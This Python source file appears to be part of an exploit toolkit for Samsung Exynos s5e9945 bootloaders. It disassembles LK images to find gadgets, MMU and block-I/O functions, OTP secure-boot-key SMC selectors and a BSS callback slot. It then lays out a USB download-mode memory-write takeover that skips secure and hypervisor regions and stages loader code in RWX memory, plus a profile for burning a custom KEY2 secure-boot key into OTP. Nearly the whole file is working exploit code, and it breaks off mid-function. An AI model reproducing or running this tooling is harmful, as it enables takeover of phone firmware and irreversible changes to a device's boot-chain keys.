#!/usr/bin/env python3
import argparse
import collections
import hashlib
import struct
import sys
from pathlib import Path

from capstone import Cs, CS_ARCH_ARM64, CS_MODE_LITTLE_ENDIAN


HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE / "signer"))
import signer
from layout import SOCS, get

LK_BASE = 0
PAGE_SIZE = 0x1000
CODE_OFFSET = 0x100
CODE_CAPACITY = 0xEE0
STAGE_OFFSET = 0x50
CONTEXT_SIZE = 0x110
STACK_OFFSET = 0x10000
PTE_PRIV_RO = 2 << 6
RESULT_OK = 0x8825EACE
PACIBSP = 0xD503237F

# s5e9945 v2 takeover layout (no legacy send_info/comp_output primitive).
# The low 747 MiB write span crosses fixed secure/hypervisor carveouts
# (notably 0xe0000000..0xe0100000 and Teegris at 0xed310000..0xed311fff).
# One non-compressed normal-path skip job advances the accumulated total
# across those carveouts without touching them; the loader work buffers are
# placed after the skip target (0xed312000) and before LK.
V2_DEST_BASE = 0xC8000000
# Static-NC staging takeover: USB DMA writes loader+bundle directly into the
# high-RAM non-cacheable (MAIR attr 0, PTE 0x701) RWX staging window at
# 0x880010000.  The loader is linked at the same page offset (0x100) it is
# staged at, so its PC-relative rodata references stay valid.  Only the BSS
# post-job callback pointer is changed by the worker stream; no LK text or
# page tables are written.
V2_STAGE_ADDRESS = 0x880010000
V2_STAGE_DECLARE_SIZE = 0x2000001       # selects static staging path (>=32MiB+1)
V2_STAGE_TRANSFER_SIZE = 0x2020000      # rounded to 0x20000 USB chunk
V2_CODE_OFFSET = 0x100
V2_CODE_ADDRESS = V2_STAGE_ADDRESS + V2_CODE_OFFSET
V2_CODE_CAPACITY = 0xF000               # room before bundle at +0x10000
V2_CALLBACK_SLOT = 0xF4F318F8
V2_BUNDLE_ADDRESS = 0x880020000         # +0x10000 inside static staging buffer
V2_BUNDLE_CAPACITY = 0x1000000
V2_DECOMPRESS_ADDRESS = 0xF0000000
V2_DECOMPRESS_CAPACITY = 0x2000000
V2_READBACK_ADDRESS = 0xF2000000
V2_READBACK_CAPACITY = 0x2000000
V2_LZMA_ADDRESS = 0xF4000000
V2_LZMA_CAPACITY = 0x4000
V2_PIT_ADDRESS = 0xF4010000
V2_PIT_CAPACITY = 0x4000
V2_SKIP_PRE_TOTAL = 0x16C00000          # linear prep before the first skip
V2_SKIP_TARGET_ADDRESS = 0xED312000     # first byte after Teegris rmem
V2_SKIP_TOTAL = V2_SKIP_TARGET_ADDRESS - V2_DEST_BASE
V2_SKIP_LENGTH = V2_SKIP_TOTAL - V2_SKIP_PRE_TOTAL
V2_SKIP_STAGE_SIZE = 0x20000
V2_SKIP_PARTITION = "PARAM"
V2_PARALLEL_BASE = 0xD1800000
V2_SKIP_BUFFER_END = V2_PARALLEL_BASE + V2_SKIP_LENGTH
V2_SKIP2_LENGTH = V2_CALLBACK_SLOT - V2_SKIP_TARGET_ADDRESS
V2_PARALLEL_SLOT = 0x1E00000
V2_SKIP2_BUFFER_END = (V2_PARALLEL_BASE + V2_PARALLEL_SLOT +
                       V2_SKIP2_LENGTH)
AUTIBSP = 0xD50323FF


def load_lk(path, soc, raw):
    layout = get(soc)
    if raw:
        return path.read_bytes(), layout
    layout, images = signer.load_stock(path, soc)
    return layout.lk(images), layout


def u32(data, offset):
    return struct.unpack_from("<I", data, offset)[0]


def pac_entry(data, at):
    return at - 4 if at >= 4 and u32(data, at - 4) == PACIBSP else at


def skip_pac(data, at):
    return at + 4 if at + 4 <= len(data) and u32(data, at) == PACIBSP else at


def find_all(data, pattern):
    matches = []
    start = 0
    while True:
        offset = data.find(pattern, start)
        if offset < 0:
            break
        matches.append(offset)
        start = offset + 1
    return matches


def unique(data, pattern, label):
    matches = find_all(data, pattern)
    if len(matches) != 1:
        raise RuntimeError(f"{label}: {len(matches)} matches")
    return matches[0]


def adrp(insn, pc):
    if insn & 0x9F000000 != 0x90000000:
        raise RuntimeError("expected ADRP")
    imm = ((insn >> 29) & 3) | (((insn >> 5) & 0x7FFFF) << 2)
    if imm & (1 << 20):
        imm -= 1 << 21
    return (pc & ~0xFFF) + (imm << 12), insn & 31


def add_imm(insn):
    if insn & 0xFF000000 != 0x91000000:
        raise RuntimeError("expected ADD immediate")
    val = (insn >> 10) & 0xFFF
    if insn >> 22 & 1:
        val <<= 12
    return val, insn & 31, insn >> 5 & 31


def l2_table(data):
    site = unique(data, struct.pack(
        "<3I", 0x9AC80A81, 0x91000063, 0xB279026D,
    ), "L2 table")
    page, reg = adrp(u32(data, site - 4), LK_BASE + site - 4)
    val, dst, src = add_imm(u32(data, site + 4))
    if (reg, dst, src) != (3, 3, 3):
        raise RuntimeError("L2 table registers")
    return page + val


def control_fns(data):
    restore = unique(data, struct.pack(
        "<4I", 0x9100001F, 0xA9500BE1, 0xD5384240, 0xD342FC00,
    ), "context restore")
    disable_tail = unique(data, struct.pack(
        "<6I", 0xD5381000, 0x927FF800, 0x927DF800,
        0xD5181000, 0xD5033FDF, 0xD65F03C0,
    ), "MMU disable")
    enable_tail = unique(data, struct.pack(
        "<6I", 0xD5381000, 0xB2400000, 0xB27E0000,
        0xD5181000, 0xD5033FDF, 0xD65F03C0,
    ), "MMU enable")
    disable = disable_tail - 0x40
    enable = enable_tail - 0x40
    head = (0xD5384240, 0xD342FC00, 0xF1000C1F)
    if (tuple(u32(data, disable + i * 4) for i in range(3)) != head or
            tuple(u32(data, enable + i * 4) for i in range(3)) != head):
        raise RuntimeError("MMU control prologue")
    return LK_BASE + restore, LK_BASE + disable, LK_BASE + enable


def mov_wide(insn):
    kind = insn & 0x7F800000
    if kind not in (0x52800000, 0x72800000):
        return None
    val = ((insn >> 5) & 0xFFFF) << (16 * ((insn >> 21) & 3))
    return val, insn & 31, insn >> 31, kind


def image_map(data):
    bss = []
    limit = min(len(data), 0x400)
    for offset in range(0, limit - 0x18 + 1, 8):
        start, duplicate, end = struct.unpack_from("<QQQ", data, offset)
        if (start == duplicate and 0x80000000 <= start < 0x1000000000 and
                start % PAGE_SIZE == 0 and start < end and
                end - start < 0x10000000):
            bss.append((start, end))
    if len(bss) != 1:
        raise RuntimeError(f"LK BSS: {bss}")
    bss_start, bss_end = bss[0]

    mappings = []
    for offset in range(0, len(data) - 0x28, 8):
        name, start, end, physical, _ = struct.unpack_from("<5Q", data, offset)
        if (start != physical or start % 0x100000 or
                not start <= bss_start < bss_end <= end or
                not 0 < bss_start - start < 0x1000000):
            continue
        name_offset = name - start
        if not 0 <= name_offset < len(data):
            continue
        name_end = data.find(b"\0", name_offset, min(len(data), name_offset + 0x80))
        if name_end < 0:
            continue
        label = data[name_offset:name_end]
        if label and all(0x20 <= value < 0x7F for value in label):
            mappings.append((start, end, label))
    mappings = sorted(set(mappings))
    if len(mappings) != 1:
        raise RuntimeError(f"LK map: {mappings}")
    return mappings[0][0], mappings[0][1], bss_start, bss_end


def refs(data, target):
    found = []
    for offset in range(0, len(data) - 0x24, 4):
        insn = u32(data, offset)
        if insn & 0x9F000000 != 0x90000000:
            continue
        page, reg = adrp(insn, LK_BASE + offset)
        for second in range(offset + 4, offset + 0x24, 4):
            add = u32(data, second)
            if add & 0xFF000000 != 0x91000000:
                continue
            val, dst, src = add_imm(add)
            if src == reg and page + val == target:
                found.append((offset, second, dst))
                break
    return found


def str_refs(data, value):
    found = []
    for offset in find_all(data, value + b"\0"):
        found.extend(refs(data, LK_BASE + offset))
    found = sorted(set(found))
    if not found:
        raise RuntimeError(f"{value.decode()} XREF not found")
    return found


def parallel(data):
    candidates = []
    for ref, _, _ in str_refs(data, b"parallel_download_init"):
        start, end = max(0, ref - 0x30), min(len(data), ref + 0x80)
        items = []
        for offset in range(start, end, 4):
            value = mov_wide(u32(data, offset))
            if value and value[3] == 0x52800000:
                items.append((offset, *value))
        for base in items:
            if base[2:] != (0, 0, 0x52800000):
                continue
            for total in items:
                if total[2:] != (2, 0, 0x52800000):
                    continue
                for slot in items:
                    if slot[2:] not in ((9, 0, 0x52800000), (10, 0, 0x52800000)):
                        continue
                    span = max(base[0], total[0], slot[0]) - min(base[0], total[0], slot[0])
                    if (span <= 0x20 and slot[1] and 2 <= total[1] // slot[1] <= 0x100 and
                            total[1] >= slot[1] * (total[1] // slot[1])):
                        candidates.append((base[1], total[1], slot[1]))
    candidates = sorted(set(candidates))
    if len(candidates) != 1:
        raise RuntimeError(f"parallel layout: {candidates}")
    return candidates[0]


def named_fn(data, value):
    prologue = (0xA9BD7BFD, 0xA90157F6, 0xA9024FF4, 0x910003FD)
    starts = set()
    for ref, _, _ in str_refs(data, value):
        found = []
        for offset in range(ref, max(-1, ref - 0x200), -4):
            if offset + 0x10 <= len(data):
                words = tuple(u32(data, offset + index * 4) for index in range(4))
                if words == prologue:
                    found.append(offset)
                    break
        if len(found) != 1:
            raise RuntimeError(f"{value.decode()} prologue")
        starts.add(found[0])
    if len(starts) != 1:
        raise RuntimeError(f"{value.decode()} funcs: {starts}")
    start = starts.pop()
    calls = []
    end = min(len(data), start + 0x100)
    for offset in range(start, end - 4, 4):
        load = u32(data, offset)
        if load & 0xFFC003E0 != 0xF9400000:
            continue
        reg = load & 31
        call = 0xD63F0000 | (reg << 5)
        if any(u32(data, at) == call
               for at in range(offset + 4, min(end, offset + 0x30), 4)):
            calls.append(((load >> 10) & 0xFFF) * 8)
    calls = sorted(set(calls))
    if len(calls) != 1:
        raise RuntimeError(f"{value.decode()} vtable")
    return LK_BASE + start, calls[0]


def io_shift(data, target):
    calls = []
    for off in range(0, len(data) - 4, 4):
        insn = u32(data, off)
        if insn & 0xFC000000 != 0x94000000:
            continue
        imm = insn & 0x03FFFFFF
        if imm & 0x02000000:
            imm -= 0x04000000
        if LK_BASE + off + imm * 4 == target:
            calls.append(off)
    shifts = collections.Counter()
    for call in calls:
        for off in range(max(0, call - 0x100), min(len(data) - 4, call + 0x40), 4):
            insn = u32(data, off)
            if insn & 0x7F800000 != 0x53000000:
                continue
            shift = (insn >> 16) & 0x3F
            if (insn >> 10) & 0x3F == 31 and 6 <= shift <= 16:
                shifts[shift] += 1
    if not shifts:
        return block_shift_v2(data)
    shift, count = shifts.most_common(1)[0]
    if count < 3 or list(shifts.values()).count(count) != 1:
        raise RuntimeError(f"block shift {shifts}")
    return shift


def block_shift_v2(data):
    """Derive the sector shift from the generic block read/write methods.

    Newer LK (s5e9945) no longer has direct callers of the blk_bread wrapper.
    The block-device vtable points at two methods that split byte counts into
    512-byte sectors (``sub w8, w3, #1; lsr wX, w8, #shift``) and divide the
    caller's sector address by ``lsr xY, block_size, #shift``.
    """
    md = Cs(CS_ARCH_ARM64, CS_MODE_LITTLE_ENDIAN)
    starts = [off for off in range(0, min(len(data), 0x1C0000) - 4, 4)
              if u32(data, off) == PACIBSP]
    hits = []
    for first, last in zip(starts, starts[1:] + [min(len(data), 0x1C0000)]):
        if last - first > 0x1000:
            continue
        ins = list(md.disasm(data[first:min(last, first + 0x100)],
                             LK_BASE + first))
        for i, insn in enumerate(ins[:-2]):
            if (insn.mnemonic != "sub" or insn.op_str != "w8, w3, #1" or
                    not any(a.mnemonic == "ldr" and "[x0, #0x28]" in a.op_str
                            for a in ins[max(0, i - 8):i])):
                continue
            for tail in ins[i + 1:i + 4]:
                if (tail.mnemonic == "lsr" and tail.op_str.startswith("w")
                        and ", w8, #" in tail.op_str):
                    hits.append((LK_BASE + first,
                                 int(tail.op_str.split("#")[1], 0)))
                    break
    shifts = {shift for _, shift in hits}
    if len(hits) != 2 or len(shifts) != 1:
        raise RuntimeError(f"block shift v2: {hits}")
    shift = shifts.pop()
    if not 6 <= shift <= 16:
        raise RuntimeError(f"block shift v2 range: {shift}")
    return shift


def _nearest_pacibsp(data, offset):
    for at in range(offset, max(-1, offset - 0x400), -4):
        if u32(data, at) == PACIBSP:
            return at
    raise RuntimeError("function start not found")


def _smc_immediates(data, start, limit=0x1000):
    """Parse movz/movk values in a function up to its first SMC."""
    md = Cs(CS_ARCH_ARM64, CS_MODE_LITTLE_ENDIAN)
    values = {}
    for insn in md.disasm(data[start:start + limit], LK_BASE + start):
        if insn.mnemonic == "movz":
            parts = insn.op_str.split(",")
            if len(parts) == 2 and parts[1].strip().startswith("#"):
                values[parts[0].strip()] = int(parts[1].split("#")[1], 0)
        elif insn.mnemonic == "movk":
            parts = insn.op_str.split(",")
            reg = parts[0].strip()
            imm = int(parts[1].split("#")[1], 0)
            shift = 0
            if len(parts) > 2 and "#" in parts[2]:
                shift = int(parts[2].split("#")[1], 0)
            old = values.get(reg, 0)
            values[reg] = (old & ~(0xFFFF << shift)) | (imm << shift)
        elif insn.mnemonic == "mov" and insn.op_str.startswith("w")                 and ", #" in insn.op_str:
            reg, imm = insn.op_str.split(",")
            values[reg.strip()] = int(imm.split("#")[1], 0)
        elif insn.mnemonic == "smc":
            return insn.address - LK_BASE, values
    raise RuntimeError("SMC instruction not found")


def otp_key2(data):
    """Derive the s5e9945 KEY2 OTP ABI and verify the LK KEY1 wrappers.

    The LK wrapper strings ("ROM_SECURE_BOOT_KEY ...") are the production
    KEY1 wrappers, not the custom-key slot:
      KEY1: write 0x001, use 0x002, check 0x100, read-use 0x101
      KEY2: write 0x016, use 0x017, check 0x114, read-use 0x115

    The original SVE-2026-3546 payload uses KEY2 0x16/0x17; the Exynos OTP
    command table (CVE-2024-56426 / otp_v20) maps the KEY2 read/check
    selectors to 0x114/0x115.  LK itself only exposes KEY1 wrappers, so the
    wrapper scan below verifies the shared struct/CRC/status ABI and the
    KEY1 command numbers, while the emitted profile uses the KEY2 commands.
    Using KEY1 (0x1/0x2/0x100/0x101) on a retail device probes/rewrites the
    factory Samsung key slot and cannot install a custom KEY2.
    """
    def wrapper(text):
        refs = str_refs(data, text)
        starts = {_nearest_pacibsp(data, ref[0]) for ref in refs}
        if len(starts) != 1:
            raise RuntimeError(f"OTP function for {text!r}: {starts}")
        start = starts.pop()
        stop = next((off for off in range(start + 4, len(data) - 4, 4)
                     if u32(data, off) == PACIBSP), start + 0x1000)
        insns = list(Cs(CS_ARCH_ARM64, CS_MODE_LITTLE_ENDIAN).disasm(
            data[start:stop], LK_BASE + start))
        _, values = _smc_immediates(data, start, stop - start)
        smc_id = values.get("w0", 0) & 0xFFFFFFFF
        selector = values.get("w1", 0) & 0xFFFFFFFF
        if smc_id != 0xC2001014:
            raise RuntimeError(f"OTP SMC id {smc_id:#x}")
        return selector, insns

    write_selector, write_insns = wrapper(
        b"[OTP] ROM_SECURE_BOOT_KEY program success\n")
    use_selector, _use_insns = wrapper(
        b"[OTP] USE_ROM_SEC_BOOT_KEY program start\n")
    check_selector, check_insns = wrapper(
        b"[OTP] ROM_SECURE_BOOT_KEY check start\n")
    read_selector, read_insns = wrapper(
        b"[OTP] USE_ROM_SEC_BOOT_KEY read: start\n")
    if (write_selector, use_selector) != (1, 2):
        raise RuntimeError(
            f"OTP KEY1 selectors: write={write_selector:#x} "
            f"use={use_selector:#x}")
    if (check_selector, read_selector) != (0x100, 0x101):
        raise RuntimeError(
            "OTP KEY1 read selectors: "
            f"check={check_selector:#x} use_read={read_selector:#x}")
    # Verify the key program function expects a 32-byte key and 0xa0-byte
    # OTP buffer, and computes a standard CRC32 (poly 0xedb88320).
    text = " | ".join(f"{i.mnemonic} {i.op_str}" for i in write_insns)
    if "cmp w1, #0x20" not in text or "mov w2, #0xa0" not in text or \
            "mov w20, #0x8320" not in text or \
            "movk w20, #0xedb8, lsl #16" not in text:
        raise RuntimeError("OTP KEY2 buffer/length/CRC layout changed")
    # Check wrapper: 0xd5d30214 = not programmed (0xd5d30213 + 1),
    # 0xd5d30213 = invalid/different key, 0 = valid/matching key.
    check_text = " | ".join(f"{i.mnemonic} {i.op_str}" for i in check_insns)
    if "mov w8, #0x213" not in check_text or \
            "movk w8, #0xd5d3, lsl #16" not in check_text:
        raise RuntimeError("OTP KEY1 check status codes changed")
    # USE read wrapper returns the value in x2 and stores it via its output
    # pointer argument.
    read_text = " | ".join(f"{i.mnemonic} {i.op_str}" for i in read_insns)
    if "mov x20, x2" not in read_text or "str x20, [x23]" not in read_text:
        raise RuntimeError("OTP USE read ABI changed")
    return {
        "smc_id": 0xC2001014,
        # KEY2 slot (custom-key flow), not the KEY1 production slot.
        "write_selector": 0x16,
        "use_selector": 0x17,
        "check_selector": 0x114,
        "use_read_selector": 0x115,
        "key1_write_selector": 1,
        "key1_use_selector": 2,
        "key1_check_selector": 0x100,
        "key1_use_read_selector": 0x101,
        "not_programmed": 0xD5D30214,
        "invalid_key": 0xD5D30213,
        "key_size": 0x20,
        "struct_size": 0xA0,
    }


def takeover_entry(data):
    """Locate the post-copy worker call overwritten by the text takeover.

    In cd_v3_smp_thread_handler the final-job path does
    ``bl <entry>; cbz w0, <toggle>; ...; eor w24, w24, #1``.  The worker is
    cold at <entry> during accumulating jobs, so replacing it avoids BSS.
    """
    eor = 0x52000318  # eor w24, w24, #1
    choices = []
    for off in range(0, min(len(data), 0x1C0000) - 4, 4):
        if u32(data, off) != eor:
            continue
        for at in range(max(0, off - 0x80), off, 4):
            word = u32(data, at)
            nxt = u32(data, at + 4)
            if word & 0xFC000000 != 0x94000000:
                continue
            if nxt & 0xFF00001F != 0x34000000:  # cbz w0, ...
                continue
            imm = word & 0x03FFFFFF
            if imm & 0x02000000:
                imm -= 0x04000000
            target = at + imm * 4
            cb = (nxt >> 5) & 0x7FFFF
            if cb & 0x40000:
                cb -= 0x80000
            cb_target = at + 4 + cb * 4
            if cb_target == off:
                choices.append(LK_BASE + target)
    choices = sorted(set(choices))
    if len(choices) != 1:
        raise RuntimeError(f"takeover entry: {[hex(x) for x in choices]}")
    return choices[0]


def sha256_fn(data):
    prefix = (
        0xA9BF7BFD,
        0x910003FD,
        0xAA0203E3,
        0x2A0103E1,
        0x52800022,
    )
    starts = []
    name_refs = {item[0] for item in str_refs(data, b"em_crypto_sha256")}
    for ref in name_refs:
        for start in range(ref, max(-1, ref - 0x80), -4):
            if start + 0x18 > len(data):
                continue
            words = tuple(u32(data, start + index * 4) for index in range(5))
            if words != prefix:
                continue
            call = u32(data, start + 0x14)
            if call & 0xFC000000 != 0x94000000:
                continue
            starts.append(pac_entry(data, start))
    starts = sorted(set(starts))
    if len(starts) != 1:
        raise RuntimeError(f"SHA-256 func: {starts}")
    start = starts[0]
    calls = 0
    target = LK_BASE + start
    for off in range(0, len(data) - 4, 4):
        insn = u32(data, off)
        if insn & 0xFC000000 != 0x94000000:
            continue
        imm = insn & 0x03FFFFFF
        if imm & 0x02000000:
            imm -= 0x04000000
        if LK_BASE + off + imm * 4 == target:
            calls += 1
    if calls < 2:
        raise RuntimeError("SHA-256 XREF not found")
    return target


def input_map(data):
    candidates = []
    for ref, _, _ in str_refs(data, b"compressed_download_init"):
        start, end = max(0, ref - 0x20), min(len(data), ref + 0x90)
        bases = []
        for offset in range(start, end, 4):
            first = mov_wide(u32(data, offset))
            if not first or first[1:] != (0, 1, 0x52800000):
                continue
            for second_offset in range(offset + 4, min(offset + 0x24, end), 4):
                second = mov_wide(u32(data, second_offset))
                if second and second[1:] == (0, 1, 0x72800000):
                    bases.append((offset, first[0] | second[0]))
        items = []
        for offset in range(start, end, 4):
            decoded = mov_wide(u32(data, offset))
            if decoded and decoded[3] == 0x52800000:
                items.append((offset, *decoded))
        for base_offset, base in bases:
            if base <= 0xFFFFFFFF:
                continue
            for total in items:
                if total[2:] != (2, 0, 0x52800000):
                    continue
                for slot in items:
                    if slot[2:] not in ((9, 0, 0x52800000), (10, 0, 0x52800000)):
                        continue
                    if slot[2] == 9 and base_offset >= min(total[0], slot[0]):
                        continue
                    if max(base_offset, total[0], slot[0]) - min(base_offset, total[0], slot[0]) > 0x24:
                        continue
                    if total[1] == slot[1] * 4:
                        candidates.append((base, total[1], slot[1]))
    candidates = sorted(set(candidates))
    if len(candidates) != 1:
        raise RuntimeError(f"input layout: {candidates}")
    return candidates[0]


def send_info(data, bss_start, bss_end):
    setters = []
    for offset in range(0, len(data) - 0x18, 4):
        words = [u32(data, offset + index * 4) for index in range(6)]
        if words[0] & 0x9F00001F != 0x90000008:
            continue
        if words[1] & 0x9F00001F != 0x90000009:
            continue
        if words[2] & 0xFFC003FF != 0xF9000100:
            continue
        if words[3] != 0x2A1F03E0:
            continue
        if words[4] & 0xFFC003FF != 0xF9000121 or words[5] != 0xD65F03C0:
            continue
        first_page, _ = adrp(words[0], LK_BASE + offset)
        second_page, _ = adrp(words[1], LK_BASE + offset + 4)
        first = first_page + ((words[2] >> 10) & 0xFFF) * 8
        second = second_page + ((words[4] >> 10) & 0xFFF) * 8
        if second == first + 8:
            setters.append((LK_BASE + offset, first))
    if len(setters) != 1:
        raise RuntimeError(f"Odin setter: {setters}")
    setter, callback = setters[0]

    callers = []
    for off in range(16, len(data), 4):
        insn = u32(data, off)
        if insn & 0xFC000000 != 0x14000000:
            continue
        imm = insn & 0x3FFFFFF
        if imm & 0x2000000:
            imm -= 0x4000000
        if LK_BASE + off + (imm << 2) != setter:
            continue
        words = [u32(data, off - 16 + index * 4) for index in range(4)]
        if words[0] & 0x9F00001F != 0x90000000:
            continue
        if words[1] & 0x9F00001F != 0x90000001:
            continue
        page0, reg0 = adrp(words[0], LK_BASE + off - 16)
        page1, reg1 = adrp(words[1], LK_BASE + off - 12)
        val0, dst0, src0 = add_imm(words[2])
        val1, dst1, src1 = add_imm(words[3])
        if (reg0, dst0, src0) != (0, 0, 0):
            continue
        if (reg1, dst1, src1) != (1, 1, 1):
            continue
        callers.append((page0 + val0, page1 + val1))
    if len(callers) != 1:
        raise RuntimeError(f"Odin registration: {callers}")
    default_send, _ = callers[0]

    uses = []
    for offset in range(0, len(data) - 0x10, 4):
        words = [u32(data, offset + index * 4) for index in range(4)]
        if words[0] & 0x9F000000 != 0x90000000:
            continue
        page, register = adrp(words[0], LK_BASE + offset)
        if words[1] & 0xFFC00000 != 0xF9400000:
            continue
        if (words[1] >> 5) & 31 != register:
            continue
        address = page + ((words[1] >> 10) & 0xFFF) * 8
        target = words[1] & 31
        if (address == callback and words[2] == 0x52800101 and
                words[3] == (0xD63F0000 | (target << 5))):
            uses.append(offset)
    if not uses:
        raise RuntimeError("Odin callback XREF not found")

    counts = collections.Counter()
    for use in uses:
        found = set()
        for offset in range(max(0, use - 0x100), use, 4):
            instruction = u32(data, offset)
            if instruction & 0x9F000000 != 0x90000000:
                continue
            page, register = adrp(instruction, LK_BASE + offset)
            for second in range(offset + 4, min(use, offset + 0x24), 4):
                load = u32(data, second)
                if (load & 0xFFC00000 == 0xF9400000 and
                        (load >> 5) & 31 == register and load & 31 == 0):
                    address = page + ((load >> 10) & 0xFFF) * 8
                    if bss_start <= address < bss_end:
                        found.add(address)
        counts.update(found)
    reply = [addr for addr, count in counts.items() if count == len(uses)]
    if len(reply) != 1 or not 0 < callback - reply[0] <= PAGE_SIZE:
        raise RuntimeError(f"Odin reply: {reply}")
    return reply[0], callback, default_send


def comp_output(data):
    candidates = []
    for offset in range(0, len(data) - 0x28, 4):
        words = [u32(data, offset + index * 4) for index in range(10)]
        if words[0] & 0x9F00001F != 0x90000008:
            continue
        if words[1] & 0xFFC003FF != 0xB9400108:
            continue
        if (words[2] != 0xF85F83B4 or words[3] != 0xAA1A03E1 or
                (words[4] & 0xFFE0FFFF) != 0xAA0003E2 or
                words[5] != 0x7100011F):
            continue
        base = mov_wide(words[6])
        if not base or base[1:] != (8, 0, 0x52800000):
            continue
        if words[7:9] != [0x9A950108, 0x8B140100]:
            continue
        if words[9] & 0xFC000000 != 0x94000000:
            continue
        candidates.append((base[0], offset))
    candidates = sorted(set(candidates))
    if len(candidates) != 1:
        raise RuntimeError(f"compressed output: {candidates}")
    base, site = candidates[0]
    values = collections.Counter()
    for offset in range(max(0, site - 0x400), min(len(data), site + 0x200), 4):
        item = mov_wide(u32(data, offset))
        if (item and item[3] == 0x52800000 and item[0] >= 0x10000 and
                item[0] <= 0x400000 and item[0] & (item[0] - 1) == 0):
            values[item[0]] += 1
    repeated = [value for value, count in values.items() if count >= 2]
    if len(repeated) != 1:
        raise RuntimeError(f"compressed block: {repeated}")
    return base, repeated[0]


def screen_fns(data):
    prologue = struct.pack(
        "<6I",
        0xA9BC7BFD, 0xA9015FFC, 0xA90257F6,
        0xA9034FF4, 0x910003FD, 0xD11383FF,
    )
    screen_printf = pac_entry(data, unique(data, prologue, "screen printf"))
    printf_addr = LK_BASE + screen_printf
    def call_target(off):
        insn = u32(data, off)
        if insn & 0xFC000000 != 0x94000000:
            return None
        imm = insn & 0x03FFFFFF
        if imm & 0x02000000:
            imm -= 0x04000000
        return LK_BASE + off + imm * 4

    calls = []
    for off in range(0, len(data) - 8, 4):
        if call_target(off) == printf_addr:
            calls.append(off)
    cursors = collections.Counter()
    for call in calls:
        cursors.update({target for off in range(max(0, call - 0x40), call, 4)
                        if (target := call_target(off)) is not None})
    cursor, count = cursors.most_common(1)[0]
    start = skip_pac(data, cursor - LK_BASE)
    words = tuple(u32(data, start + index * 4) for index in range(4))
    if (count * 2 < len(calls) or list(cursors.values()).count(count) != 1 or
            words[0] & 0x9F00001F != 0x90000008 or
            words[1] & 0xFFC003FF != 0xB9400100 or
            not (words[2] == 0xD65F03C0 or
                 (words[2] == AUTIBSP and words[3] == 0xD65F03C0))):
        raise RuntimeError(f"screen cursor: {cursors}")

    updates = collections.Counter(
        target for call in calls if (target := call_target(call + 4)) is not None
    )
    if not updates:
        raise RuntimeError("display update XREF not found")
    update, count = updates.most_common(1)[0]
    if count < 10 or list(updates.values()).count(count) != 1:
        raise RuntimeError(f"display update: {updates}")
    start = skip_pac(data, update - LK_BASE)
    if tuple(u32(data, start + index * 4) for index in range(3)) != (
            0xA9BE7BFD, 0xF9000BF3, 0x910003FD):
        raise RuntimeError("display update prologue")
    return cursor, printf_addr, update


def diagnose(data, layout):
    global LK_BASE
    LK_BASE = 0
    results = []

    def format_value(value):
        if isinstance(value, int):
            return f"{value:#x}"
        if isinstance(value, (tuple, list)):
            return "(" + ", ".join(format_value(item) for item in value) + ")"
        return str(value)

    def run(name, fn):
        try:
            value = fn()
        except Exception as exc:
            results.append((name, "FAIL", str(exc)))
            return None
        results.append((name, "PASS", format_value(value)))
        return value

    image = run("image_map", lambda: image_map(data))
    if image is None:
        bss_lo = bss_hi = 0
    else:
        LK_BASE, _, bss_lo, bss_hi = image
    run("control_fns", lambda: control_fns(data))
    if layout.code_area == "alias":
        run("l2_table", lambda: l2_table(data))
    else:
        results.append(("l2_table", "SKIP", "code_area=download"))
    run("input_map", lambda: input_map(data))
    run("parallel", lambda: parallel(data))
    run("comp_output", lambda: comp_output(data))
    if image is not None:
        run("send_info", lambda: send_info(data, bss_lo, bss_hi))
    else:
        results.append(("send_info", "SKIP", "image_map failed"))
    named = {}
    for name in (b"blk_bread", b"blk_bwrite"):
        named[name] = run(
            f"named_fn({name.decode()})",
            lambda value=name: named_fn(data, value),
        )
    if named.get(b"blk_bread") is not None:
        run("io_shift", lambda: io_shift(data, named[b"blk_bread"][0]))
    else:
        results.append(("io_shift", "SKIP", "blk_bread unresolved"))
    run("sha256_fn", lambda: sha256_fn(data))
    run("screen_fns", lambda: screen_fns(data))

    width = max(len(name) for name, _, _ in results)
    passed = sum(status == "PASS" for _, status, _ in results)
    failed = sum(status == "FAIL" for _, status, _ in results)
    skipped = sum(status == "SKIP" for _, status, _ in results)
    for name, status, detail in results:
        print(f"{name:<{width}} {status:<4}  {detail}")
    print(f"{passed} pass, {failed} fail, {skipped} skipped")


def resolve_v2(data, layout, path):
    """Resolver path for the s5e9945 op102 accumulated-write takeover."""
    global LK_BASE
    LK_BASE, _, bss_lo, bss_hi = image_map(data)
    in_base, in_total, in_slot = input_map(data)
    par_base, par_total, par_slot = parallel(data)
    bread, read_slot = named_fn(data, b"blk_bread")
    bwrite, write_slot = named_fn(data, b"blk_bwrite")
    if write_slot != read_slot + 8:
        raise RuntimeError("block I/O vtable")
    shift = io_shift(data, bread)
    sha256 = sha256_fn(data)
    cursor, screen, update = screen_fns(data)
    otp = otp_key2(data)
    entry = takeover_entry(data)
    code = V2_CODE_ADDRESS
    code_cap = V2_CODE_CAPACITY
    if not LK_BASE < entry < bss_lo:
        raise RuntimeError("takeover entry outside text")
    if not (V2_STAGE_ADDRESS <= code < code + code_cap <= V2_BUNDLE_ADDRESS):
        raise RuntimeError("loader outside static-NC staging window")
    if code != V2_STAGE_ADDRESS + V2_CODE_OFFSET:
        raise RuntimeError("loader page offset is not preserved")
    if V2_CODE_OFFSET + code_cap > V2_BUNDLE_ADDRESS - V2_STAGE_ADDRESS:
        raise RuntimeError("loader capacity overlaps staged bundle")
    if (V2_BUNDLE_ADDRESS + V2_BUNDLE_CAPACITY >
            V2_STAGE_ADDRESS + V2_STAGE_TRANSFER_SIZE):
        raise RuntimeError("staged bundle exceeds static-NC transfer")
    if V2_STAGE_DECLARE_SIZE < 0x2000001:
        raise RuntimeError("declared size does not select static staging")
    rounded = (V2_STAGE_DECLARE_SIZE + V2_SKIP_STAGE_SIZE - 1) & \
        -(V2_SKIP_STAGE_SIZE)
    if rounded != V2_STAGE_TRANSFER_SIZE:
        raise RuntimeError("static staging transfer size mismatch")
    if not bss_lo <= V2_CALLBACK_SLOT < bss_hi:
        raise RuntimeError("callback slot outside LK BSS")
    helpers = {
        "blk_bread": bread, "blk_bwrite": bwrite, "sha256": sha256,
        "screen_cursor": cursor, "screen_printf": screen,
        "display_update": update,
    }
    for name, addr in helpers.items():
        if code <= addr < code + code_cap:
            raise RuntimeError(f"{name} overlaps loader code region")
    bundle_region = ("bundle", V2_BUNDLE_ADDRESS, V2_BUNDLE_CAPACITY)
    word_regions = [
        ("decompress", V2_DECOMPRESS_ADDRESS, V2_DECOMPRESS_CAPACITY),
